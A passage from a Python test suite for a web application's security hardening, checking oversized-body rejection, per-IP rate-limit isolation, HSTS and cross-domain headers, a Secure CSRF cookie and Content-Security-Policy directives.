            assert oversize_res.status_code == 413, f"Expected 413 for oversized body, got {oversize_res.status_code}"
            _settings.MAX_REQUEST_BODY_BYTES = orig_max_body

            # 25e. Dedicated endpoint rate-limit bucket (active_probe: 60/60s) isolates per client IP
            probe_ip = "198.51.100.79"
            other_ip = "198.51.100.80"
            for _ in range(60):
                assert _rl.check_bucket_rate("active_probe", probe_ip, max_requests=60, window=60.0)
            r_probe_limited = await client.post(
                "/api/streams/play",
                json={},
                headers={"X-Real-IP": probe_ip, "X-CSRF-Token": tor_csrf_token},
            )
            assert r_probe_limited.status_code == 429, f"Expected 429 when active_probe bucket exhausted, got {r_probe_limited.status_code}"
            r_other_ok = await client.post(
                "/api/streams/play",
                json={},
                headers={"X-Real-IP": other_ip, "X-CSRF-Token": tor_csrf_token},
            )
            assert r_other_ok.status_code != 429, f"Other client IP should not be rate limited, got {r_other_ok.status_code}"

            # 25f. HTTPS headers (HSTS, X-Permitted-Cross-Domain-Policies, Secure CSRF cookie) and tightened CSP
            https_csrf = await client.get(
                "/api/security/csrf",
                headers={"X-Forwarded-Proto": "https"},
            )
            assert https_csrf.status_code == 200
            assert "strict-transport-security" in https_csrf.headers
            assert https_csrf.headers.get("x-permitted-cross-domain-policies") == "none"
            set_cookie_hdr = https_csrf.headers.get("set-cookie", "").lower()
            assert "worldcams_csrf=" in set_cookie_hdr and "secure" in set_cookie_hdr, f"Expected Secure flag on CSRF cookie: {set_cookie_hdr}"
            csp = https_csrf.headers.get("content-security-policy", "")
            assert "frame-src 'self'" in csp and "media-src 'self' blob:" in csp and "connect-src 'self' blob:" in csp, f"CSP not tightened: {csp}"
            assert "frame-ancestors 'self'" in csp
            print("    -> Enhanced WAF hardening (SSRF RFC1918, trusted proxy isolation, body WAF/413, buckets, HSTS/CSP) verified")
        finally:
            _settings.ALLOW_PRIVATE_CAMERA_IPS = orig_allow_priv
            _settings.TRUSTED_PROXIES = orig_trusted
            _settings.MAX_REQUEST_BODY_BYTES = orig_max_body
            for ip_k in synth_ips:
                _rl.reset_client(ip_k)

    print("\n[✓] ALL TESTS PASSED SUCCESSFULLY!")

if __name__ == "__main__":
    asyncio.run(test_full_pipeline())

